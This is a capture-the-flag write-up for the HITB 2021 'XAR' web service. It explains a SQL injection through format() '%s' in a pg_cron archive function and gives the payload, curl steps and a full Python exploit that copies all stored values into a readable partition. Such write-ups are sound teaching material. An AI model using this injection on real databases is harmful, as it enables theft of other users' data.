# XAR — Writeup / Solution Guide

**Competition:** HITB SecConf CTF 2021
**Category:** web
**Service:** XAR (TypeScript / Express + tsoa), backed by PostgreSQL 14 + `pg_cron`
**Port:** 3000 (HTTP)

> Goal: A checker continuously stores the secret flag into the `data` table of the
> XAR service (under some project, key `flagkey`). Steal that flag.

---

## 1. Architecture & data flow

XAR is a tiny key-value store. Clients create *projects* and store/fetch `(k, v)`
rows. The interesting part is how stale data is **archived**.

### Tables (`target/docker/init.sql`)

```sql
projects       (id uuid PK, ts, name varchar(128) UNIQUE, active bool)
data           (project_id, ts, k varchar(32), v varchar(128), UNIQUE(project_id,k))   -- "live" data
archived_data  (project_id, ts, k, v, UNIQUE(project_id,k))
               PARTITION BY LIST(project_id)                                            -- cold storage
```

### HTTP API (`target/src/projects/projectsController.ts`, port 3000, `/docs` = Swagger)

| Method | Path                       | Body                | Effect                                   |
|--------|----------------------------|---------------------|------------------------------------------|
| POST   | `/projects`               | `{"name":"..."}`    | create/merge project → returns `id` (UUID)|
| GET    | `/projects/{id}`          |                     | project info (incl. `active` flag)      |
| POST   | `/projects/{id}`          | `{"k":"..","v":".."}`| upsert one `(k,v)` row in `data`        |
| GET    | `/projects/{id}/{k}`      |                     | returns `v`; reads `data` if `active`, else `archived_data` |

`getData` chooses the table from the project's `active` flag:

```ts
let table = project["active"] ? "data" : "archived_data";
let res = await knex(table).where({ project_id: projectId, k: k }).select("v");
```

### Archiving (the heart of the challenge)

`pg_cron` runs two PL/pgSQL functions (`init.sql`):

* `archive()`  — every minute (`* * * * *`). For every project whose `data`
  rows are older than **2 minutes** it:
  1. creates a per-project partition `data_<name>` of `archived_data`,
  2. marks the project `active=false`,
  3. moves that project's rows from `data` → `archived_data`.

* `cleanup()` — every 5 min (`*/5 * * * *`). Drops partitions of projects
  inactive for 30 min (and deletes the project). So exfiltrated data lives
  ~30 min before being wiped.

### The checker / seeder

A checker (the `seeder`/`flag_checker` service) periodically creates a fresh
random project and writes the **secret flag** as `v` with key `flagkey` into the
live `data` table. After ~2 minutes of inactivity that project is archived and
the flag moves to `archived_data`. New flag rows keep landing in `data` all the
time, so at any instant `data` contains the most recent flag value(s).

---

## 2. The vulnerability — SQL injection via `format()` `%s`

In `archive()` the per-project partition is created with:

```sql
execute format('create table data_%s partition of archived_data for values in (%L);',
               p.name, p.project_id);
```

`format()`'s **`%s` is plain unquoted text substitution** (unlike `%L`, which
quotes a literal). `p.name` is the attacker-controlled project name. So a
project name containing SQL is spliced **raw** into a `CREATE TABLE` statement
and then run with PL/pgSQL `EXECUTE`.

`EXECUTE` runs the *whole* built string and supports multiple statements
separated by `;`. The `exception when others then end;` around it only swallows
errors *after* they happen — it does not sandbox the execution.

### Why the classic payload does not error out

A naive payload `_();insert into ... ;--` makes the built string:

```sql
create table data__();insert into archived_data select '<COLLECTOR>',now(),row_number()over(),v from data;-- partition of archived_data for values in ('<INJ_ID>');
```

You might expect `create table data__()` (empty column list) to be a syntax
error — it is **not**. PostgreSQL accepts `CREATE TABLE name ()` and creates a
zero-column table. So statement **#1 succeeds** (a junk table `data__` is
created), which means `EXECUTE` keeps going and statement **#2 — our malicious
`INSERT` — runs too**. (On the next cron tick `data__` already exists, #1 errors
and the INSERT is skipped, but one successful run is all we need.) The trailing
`--` comments out the original `partition of archived_data for values in (...)`.

> Empirically verified on PostgreSQL 14: `create table data__()` succeeds and
> creates an empty table; a following `;`-chained `INSERT` inside the same
> `EXECUTE` is executed. If statement #1 *does* raise (syntax/runtime error),
> later statements are skipped — which is exactly why the payload is shaped so
> that #1 is the *valid* zero-column `CREATE TABLE`.

---

## 3. Exploit strategy

We cannot read another project's data directly (we don't know the checker's
project id, and `getData` only returns rows of the project id we pass). But we
control a `CREATE TABLE ... INSERT ... SELECT v FROM data` that runs as
superuser-ish SQL. `SELECT v FROM data` reads **every** live value — including
the checker's flag. We just need a place for those copied rows to land that *we
can read back*.

The trick:

1. **Create a "collector" project** (e.g. name `hack`) and put a dummy row in it.
2. **Wait ~2–3 min** for `archive()` to archive the collector. This creates the
   collector's partition `data_hack` of `archived_data` and flips the collector
   to `active=false` (so future `getData` for the collector reads from
   `archived_data`).
3. **Create an "injection" project** whose `name` is the SQLi payload. The
   payload's `INSERT ... SELECT v FROM data` copies every current `v` in `data`
   into `archived_data` **under the collector's project_id**, using
   `row_number() over()` to generate unique integer keys (1, 2, 3, …) so the
   `UNIQUE(project_id,k)` constraint is satisfied. Put one row in this project so
   `archive()` will process it.
4. **Wait ~2–3 min** for `archive()` to process the injection project. The
   payload fires; the flag value(s) are now stored in the collector's partition
   with keys 1, 2, 3, …
5. **Read the flag back**: `GET /projects/<collector_id>/1`, `/2`, `/3`, … — one
   of them is the flag.

The payload (name of the injection project), with `<COLLECTOR_ID>` = the
collector's UUID:

```
_();insert into archived_data select'<COLLECTOR_ID>',now(),row_number()over(),v from data;--
```

After `format('create table data_%s partition of archived_data for values in (%L);', name, inj_id)`
this becomes:

```sql
create table data__();                                         -- #1: creates empty junk table (valid, no error)
insert into archived_data select'<COLLECTOR_ID>',now(),row_number()over(),v from data;  -- #2: copies ALL live v's into collector's partition
-- partition of archived_data for values in ('<INJ_ID>');      -- #3: commented out
```

`INSERT ... SELECT` column mapping for `archived_data(project_id, ts, k, v)`:

| column      | value                                |
|-------------|--------------------------------------|
| project_id  | `'<COLLECTOR_ID>'` (constant)        |
| ts          | `now()`                              |
| k           | `row_number() over()` → 1, 2, 3, …  |
| v           | `v` from every row currently in `data` |

So every live value in `data` — including the checker's flag — is copied into
the collector's partition, each under a fresh integer key.

---

## 4. Step-by-step exploit (HTTP)

Target host: `http://target:3000` (use `127.0.0.1` locally). All calls are JSON.

```bash
BASE=http://target:3000

# (a) Create the collector project and remember its UUID.
COLLECTOR_ID=$(curl -s -X POST "$BASE/projects" \
  -H 'Content-Type: application/json' \
  -d '{"name":"hack"}' | tr -d '"')
echo "collector=$COLLECTOR_ID"

# (b) Put a dummy row in it (k=0, v=-) so archive() has something to move.
curl -s -X POST "$BASE/projects/$COLLECTOR_ID" \
  -H 'Content-Type: application/json' \
  -d '{"k":"0","v":"-"}'

# (c) Wait for archive() to archive the collector (data must be >2min stale).
#     archive cron runs every minute, threshold = 2 minutes -> ~150-200s is enough.
#     The reference sploit sleeps 6*60 to be safe; ~180s works in practice.
sleep 200

# (d) Create the INJECTION project. Its name IS the SQLi payload.
INJ_NAME="_();insert into archived_data select'${COLLECTOR_ID}',now(),row_number()over(),v from data;--"
INJ_ID=$(curl -s -X POST "$BASE/projects" \
  -H 'Content-Type: application/json' \
  -d "{\"name\":\"$INJ_NAME\"}" | tr -d '"')
echo "injection=$INJ_ID"

# (e) Put one row in the injection project so archive() will pick it up.
curl -s -X POST "$BASE/projects/$INJ_ID" \
  -H 'Content-Type: application/json' \
  -d '{"k":"key","v":"value"}'

# (f) Wait for archive() to process the injection project -> payload fires.
sleep 200

# (g) Read the collector's archived data at integer keys 1..N until you hit the flag.
for i in $(seq 1 50); do
  echo -n "key=$i  -> "
  curl -s "$BASE/projects/$COLLECTOR_ID/$i"
  echo
done
```

One of the printed values is the flag (the checker's `flagkey` value, plus
`value` from the injection project, plus any other live rows). Submit it:

```bash
curl -X POST http://flag_checker:5000/check \
  -H 'Content-Type: application/json' \
  -d '{"flag":"***REDACTED***","writeup":"SQLi in archive() via format() %s on project name; copied data.v into collector archive partition and read it back"}'
```

---

## 5. Full exploit script (reference)

Adapted from the official sploit
(`HITB-CyberWeek/hitbsecconf-ctf-2021/sploits/xar/sploit.py`); shortened waits
because the archive threshold is 2 min and the cron ticks every minute.

```python
#!/usr/bin/env python3
import requests, time, sys

BASE = "http://target:3000"
PROJECTS = BASE + "/projects"
PROJECT  = BASE + "/projects/{pid}"
DATA     = BASE + "/projects/{pid}/{k}"

WAIT = 200   # > 2 min (archive threshold) + cron tick margin. Use 360 to be safe.

def post(url, **kw):
    r = requests.post(url, timeout=10, **kw); r.raise_for_status(); return r

# (1) collector project + dummy row
collector = post(PROJECTS, json={"name": "hack"}).json()
post(PROJECT.format(pid=collector), json={"k": "0", "v": "-"})
print("[+] collector:", collector)

time.sleep(WAIT)                       # let archive() create data_hack partition

# (2) injection project (name = SQLi payload) + a row so archive() processes it
payload = (f"_();insert into archived_data select'{collector}',"
           f"now(),row_number()over(),v from data;--")
inj = post(PROJECTS, json={"name": payload}).json()
post(PROJECT.format(pid=inj), json={"k": "key", "v": "value"})
print("[+] injection:", inj)

time.sleep(WAIT)                       # let archive() fire the payload

# (3) read back keys 1..N from the (now archived) collector
for i in range(1, 100):
    r = requests.get(DATA.format(pid=collector, k=i), timeout=10)
    if r.status_code == 200:
        print(f"[+] {i}: {r.json()}")
```

---

## 6. Why it works — key facts to remember

* `format('%s', name)` is **not** a quoted identifier; the project name is
  injected verbatim into a `CREATE TABLE` run by `EXECUTE`.
* `EXECUTE` executes the **entire** string, including `;`-chained statements.
* `CREATE TABLE data__()` (empty column list) is **valid** in PostgreSQL — it
  creates a zero-column table and does *not* raise, so the chained `INSERT`
  after it is reached and runs.
* The chained `INSERT ... SELECT v FROM data` runs in the DB session and reads
  **all** live rows of `data` — including the checker's flag — and writes them
  into the collector's `archived_data` partition (which already exists because
  we pre-archived the collector).
* `row_number() over()` provides distinct integer keys so the copied rows fit
  the `UNIQUE(project_id, k)` constraint; we then read them back at keys 1, 2, …
* `getData` reads from `archived_data` once the collector is `active=false`
  (set by `archive()`), so the copied flag is reachable via the normal API.
* Timing: archive cron = every 1 min, staleness threshold = 2 min → wait a bit
  over 2 minutes after creating each project (the reference sploit uses 6 min to
  be safe). Cleanup wipes partitions after 30 min, so read the flag promptly.
* The flag value follows the contest's standard `***REDACTED***` format; copy it
  exactly as returned by the API and submit it to the flag checker.

---

## 7. Pitfalls / troubleshooting

* **Two waits are required.** First to archive the collector (creates its
  partition), second to archive the injection project (fires the payload).
  Skipping the first means the `INSERT` targets a non-existent partition and
  silently fails (exception swallowed) — no flag.
* **The injection project never really archives.** Its partition is never
  created (the `CREATE TABLE ... partition of` was hijacked into
  `create table data__()`), so `archive()`'s own move-step for that project
  errors out and its row stays in `data` — harmless; the flag is already copied.
* **Name length.** The payload is ~110 chars, under the `varchar(128)` limit.
  Keep the collector UUID in the payload; do not exceed 128 chars.
* **`UNIQUE(name)`** — if you re-run, change the collector name or delete old
  projects; otherwise `onConflict().merge()` reuses the existing row.
* **Don't wait too long.** Read the flag within ~25 min, before `cleanup()`
  drops the collector's partition.